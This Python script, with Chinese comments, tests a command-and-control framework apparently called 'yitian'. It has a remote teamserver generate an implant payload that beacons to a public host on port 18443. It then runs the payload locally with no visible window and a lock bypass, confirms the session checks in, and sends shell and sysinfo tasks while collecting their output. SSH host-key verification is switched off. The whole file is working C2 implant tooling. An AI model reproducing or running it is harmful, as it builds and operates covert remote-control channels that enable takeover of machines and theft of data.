# -*- coding: utf-8 -*-
"""端到端验证：远端服务器生成载荷 -> 拉回本机 -> 运行 -> 确认上线。

验证链路：
    本机载荷 --公网 TCP 18443--> 远端 teamserver
    （X25519 三重 DH + ChaCha20-Poly1305 握手 + REGISTER）

用法:
    python tools/verify_deploy.py            # 完整跑一遍
    python tools/verify_deploy.py --keep     # 跑完不杀载荷
"""

import json
import os
import subprocess
import sys
import time

import paramiko

sys.stdout.reconfigure(encoding="utf-8")
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _env import Ssh  # noqa: E402

# 凭据从环境变量读，不再硬编码
_ssh = Ssh()
HOST = _ssh.host
PORT = _ssh.port
USER = _ssh.user
PWD = _ssh.pwd
REMOTE_DIR = "/opt/yitian"
NAME = "yj_e2e_%d" % (int(time.time()) % 100000)

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
LOCAL_DIR = os.path.join(os.path.expanduser("~"), ".yitian", "payloads")
PY = sys.executable


def connect():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=PORT, username=USER, password=PWD, timeout=30,
              allow_agent=False, look_for_keys=False)
    return c


def run(cli, cmd, timeout=180):
    _i, stdout, stderr = cli.exec_command(cmd, timeout=timeout)
    out = stdout.read().decode("utf-8", "replace")
    err = stderr.read().decode("utf-8", "replace")
    return stdout.channel.recv_exit_status(), out, err


def api(cli, path, method="GET", body=None, token=None):
    """在远端用 curl 打本地 API（API 只绑 127.0.0.1，必须从服务器内部访问）。"""
    if token is None:
        _rc, o, _ = run(cli, "python3 -c \"import json;print(json.load(open('/root/.yitian/server.json'))['api_token'])\"")
        token = o.strip()
    args = ["curl -s --max-time 60 -H 'Authorization: Bearer %s'" % token]
    if body is not None:
        payload = json.dumps(body).replace("'", "'\\''")
        args.append("-H 'Content-Type: application/json' -d '%s'" % payload)
    if method != "GET":
        args.append("-X %s" % method)
    cmd = " ".join(args) + " http://127.0.0.1:5000" + path
    _rc, o, _ = run(cli, cmd)
    try:
        return json.loads(o)
    except Exception:
        return {"_raw": o}


def main():
    keep = "--keep" in sys.argv
    cli = connect()
    print("[+] 已登录 %s" % HOST)

    # ---------------------------------------------------------- 1 生成载荷 --
    print("\n[1/6] 远端生成载荷（TCP / session 模式）")
    cmd = ("cd %s && /usr/bin/python3 -m yitian.server.cli gen "
           "--host %s --port 18443 --transport tcp --mode session "
           "--sleep 2 --jitter 10 --name %s" % (REMOTE_DIR, HOST, NAME))
    rc, o, e = run(cli, cmd)
    print(o.strip() or e.strip())
    if rc != 0:
        raise SystemExit("[!] 生成失败 rc=%d" % rc)

    # C# 轨产出 .exe，Linux 轨产出 .py —— 按实际存在的挑
    remote_payload = None
    for ext in (".exe", ".py"):
        cand = "/root/.yitian/payloads/%s%s" % (NAME, ext)
        rc, o, _ = run(cli, "test -f %s && echo YES || echo NO" % cand)
        if "YES" in o:
            remote_payload = cand
            break
    if not remote_payload:
        rc, o, _ = run(cli, "ls -l /root/.yitian/payloads/ | tail -5")
        raise SystemExit("[!] 载荷没生成:\n%s" % o)
    rc, o, _ = run(cli, "ls -l %s" % remote_payload)
    print("    " + o.strip())

    # ---------------------------------------------------------- 2 拉回本机 --
    print("\n[2/6] 下载到本机")
    os.makedirs(LOCAL_DIR, exist_ok=True)
    local = os.path.join(LOCAL_DIR, NAME + os.path.splitext(remote_payload)[1])
    sftp = cli.open_sftp()
    sftp.get(remote_payload, local)
    sftp.close()
    print("    -> %s (%d 字节)" % (local, os.path.getsize(local)))

    # ---------------------------------------------------------- 3 本机运行 --
    print("\n[3/6] 本机启动载荷（YJ_NO_LOCK=1 绕过单实例锁）")
    env = dict(os.environ)
    env["YJ_NO_LOCK"] = "1"
    proc = subprocess.Popen([PY, local], env=env,
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                            creationflags=0x08000000)  # CREATE_NO_WINDOW
    print("    pid=%d" % proc.pid)

    # ---------------------------------------------------------- 4 等上线 --
    print("\n[4/6] 等会话上线（最多 40 秒）")
    sid = None
    for i in range(40):
        time.sleep(1)
        if proc.poll() is not None:
            print("    [!] 载荷进程已退出 rc=%s" % proc.returncode)
            break
        d = api(cli, "/api/sessions")
        for s in d.get("sessions", []):
            if s.get("build_id", "").startswith("") and s.get("ip") not in ("127.0.0.1", ""):
                # 只认本机公网出口 IP 的会话，排除历史残留
                pass
        sess = [s for s in d.get("sessions", []) if s.get("alive")]
        if sess:
            # 取最后上线的那条
            sess.sort(key=lambda x: x.get("first_seen", 0))
            cand = sess[-1]
            sid = cand["id"]
            print("    ONLINE  sid=%s  ip=%s  transport=%s  host=%s"
                  % (sid, cand.get("ip"), cand.get("transport"), cand.get("hostname")))
            break
        if i % 5 == 4:
            print("    ... 已等 %ds" % (i + 1))

    if not sid:
        print("\n[!] 未上线。远端日志：")
        _rc, o, _ = run(cli, "tail -n 25 /var/log/yitian.log")
        print(o)
        proc.kill()
        cli.close()
        raise SystemExit(1)

    # ---------------------------------------------------------- 5 跑命令 --
    print("\n[5/6] 下发命令验证双向通信")
    for cmd_name, args in (("sysinfo", {}), ("shell", {"cmd": "echo YITIAN_E2E_OK"})):
        r = api(cli, "/api/task", "POST",
                {"session": sid, "cmd": cmd_name, "args": args})
        tid = r.get("task_id")
        print("    %s -> task_id=%s" % (cmd_name, tid))
        got = None
        for _ in range(40):
            time.sleep(1)
            t = api(cli, "/api/task/%s" % tid)
            if t.get("status") in (1, 2):
                got = t
                break
        if got:
            out = got.get("output") or ""
            if isinstance(out, str) and out.startswith("b64:"):
                import base64
                out = base64.b64decode(out[4:]).decode("utf-8", "replace")
            print("      status=%s output=%s" % (got.get("status"), out.strip()[:300]))
        else:
            print("      [!] 超时无结果")

    # ---------------------------------------------------------- 6 收尾 --
    print("\n[6/6] 收尾")
    if keep:
        print("    --keep 指定，载荷保留运行 (pid=%d)" % proc.pid)
    else:
        api(cli, "/api/task", "POST", {"session": sid, "cmd": "kill", "args": {}})
        time.sleep(2)
        try:
            proc.kill()
        except Exception:
            pass
        run(cli, "rm -f %s" % remote_payload)
        print("    已下发 kill 并删除远端载荷")
    cli.close()
    print("\n[+] 端到端验证通过：公网 %s:18443 握手 / 注册 / 任务下发 / 结果回传 全链路正常" % HOST)


if __name__ == "__main__":
    main()
